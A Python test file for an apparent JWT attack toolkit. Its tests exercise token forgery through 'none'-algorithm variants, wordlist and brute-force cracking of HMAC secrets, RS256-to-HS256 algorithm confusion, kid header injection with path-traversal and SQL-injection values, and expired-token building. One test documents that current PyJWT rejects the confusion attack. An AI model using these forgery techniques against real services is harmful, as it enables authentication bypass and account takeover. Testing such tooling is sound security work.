import jwt as pyjwt
import pytest

from core import decoder, encoder
from attacks import none_alg, weak_secret, alg_confusion, kid_injection, expired_token


# ---------------------------------------------------------------- none_alg

def test_none_alg_generates_expected_variants():
    token = encoder.encode_hs256({}, {"user": "alice"}, "irrelevant")
    candidates = none_alg.generate_candidates(token)
    algs = [decoder.decode(t)["header"]["alg"] for _, t in candidates]
    assert set(algs) == {"none", "None", "NONE", "nOnE"}


def test_none_alg_candidates_have_no_signature():
    token = encoder.encode_hs256({}, {"user": "alice"}, "irrelevant")
    for _, forged in none_alg.generate_candidates(token):
        assert forged.endswith(".")
        assert decoder.decode(forged)["signature_b64"] == ""


def test_none_alg_preserves_payload():
    token = encoder.encode_hs256({}, {"user": "alice", "is_admin": False}, "irrelevant")
    for _, forged in none_alg.generate_candidates(token):
        assert decoder.decode(forged)["payload"] == {"user": "alice", "is_admin": False}


# ------------------------------------------------------------- weak_secret

def test_crack_with_wordlist_finds_known_secret():
    token = encoder.encode_hs256({}, {"user": "alice"}, "hunter2")
    found = weak_secret.crack_with_wordlist(token, ["wrong1", "wrong2", "hunter2"])
    assert found == "hunter2"


def test_crack_with_wordlist_returns_none_when_absent():
    token = encoder.encode_hs256({}, {"user": "alice"}, "hunter2")
    found = weak_secret.crack_with_wordlist(token, ["wrong1", "wrong2"])
    assert found is None


def test_crack_with_bruteforce_finds_short_secret_within_space():
    token = encoder.encode_hs256({}, {"user": "alice"}, "ab")
    found = weak_secret.crack_with_bruteforce(token, charset="abc", max_length=2)
    assert found == "ab"


def test_crack_with_bruteforce_terminates_when_outside_space():
    token = encoder.encode_hs256({}, {"user": "alice"}, "zzzz_outside")
    found = weak_secret.crack_with_bruteforce(token, charset="ab", max_length=2)
    assert found is None


# ----------------------------------------------------------- alg_confusion

def _rsa_keypair_pem():
    from cryptography.hazmat.primitives.asymmetric import rsa
    from cryptography.hazmat.primitives import serialization

    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    private_pem = key.private_bytes(
        encoding=serialization.Encoding.PEM,
        format=serialization.PrivateFormat.TraditionalOpenSSL,
        encryption_algorithm=serialization.NoEncryption(),
    ).decode()
    public_pem = key.public_key().public_bytes(
        encoding=serialization.Encoding.PEM,
        format=serialization.PublicFormat.SubjectPublicKeyInfo,
    ).decode()
    return private_pem, public_pem


def test_alg_confusion_forged_signature_verifies_with_public_key_as_hmac_secret():
    """The crypto primitive itself: HMAC(public_key_pem, signing_input) must
    match what a hand-rolled verifier using the public key as a symmetric
    secret would compute — this is the actual vulnerability being tested."""
    import hmac as hmac_mod
    import hashlib

    _, public_pem = _rsa_keypair_pem()
    header = {"alg": "RS256", "typ": "JWT"}
    payload = {"user": "alice", "is_admin": False}

    forged = alg_confusion.forge_hs256_using_rsa_public_key(header, payload, public_pem)
    header_b64, payload_b64, sig_b64 = forged.split(".")

    expected_sig = hmac_mod.new(public_pem.encode(), f"{header_b64}.{payload_b64}".encode(), hashlib.sha256).digest()
    from core.encoder import b64url_encode
    assert sig_b64 == b64url_encode(expected_sig)


def test_alg_confusion_is_rejected_by_up_to_date_pyjwt():
    """Documents the defense this attack runs into against a modern PyJWT
    verifier — if this ever starts passing, PyJWT's protection changed and
    the README's claims need re-checking."""
    _, public_pem = _rsa_keypair_pem()
    header = {"alg": "RS256", "typ": "JWT"}
    payload = {"user": "alice", "is_admin": False}
    forged = alg_confusion.forge_hs256_using_rsa_public_key(header, payload, public_pem)

    with pytest.raises(pyjwt.exceptions.InvalidKeyError):
        pyjwt.decode(forged, public_pem, algorithms=["RS256", "HS256"])


# ------------------------------------------------------------- kid_injection

def test_kid_injection_covers_path_traversal_and_sqli_payloads():
    candidates = kid_injection.generate_candidates({"typ": "JWT"}, {"user": "alice"}, forged_secret="")
    kids = [decoder.decode(t)["header"]["kid"] for _, t in candidates]
    assert "/dev/null" in kids
    assert any("UNION SELECT" in k for k in kids)


def test_kid_injection_tokens_are_signed_with_forged_secret():
    candidates = kid_injection.generate_candidates({"typ": "JWT"}, {"user": "alice"}, forged_secret="s3cret")
    for _, token in candidates:
        assert encoder.verify_hs256(token, "s3cret")


# -------------------------------------------------------------- expired_token

def test_expired_token_has_exp_in_the_past_and_valid_signature():
    import time

    token = expired_token.build_expired_token({}, {"user": "alice"}, "s3cret", expired_by_seconds=100)
    decoded = decoder.decode(token)
    assert decoded["payload"]["exp"] < int(time.time())
    assert encoder.verify_hs256(token, "s3cret")
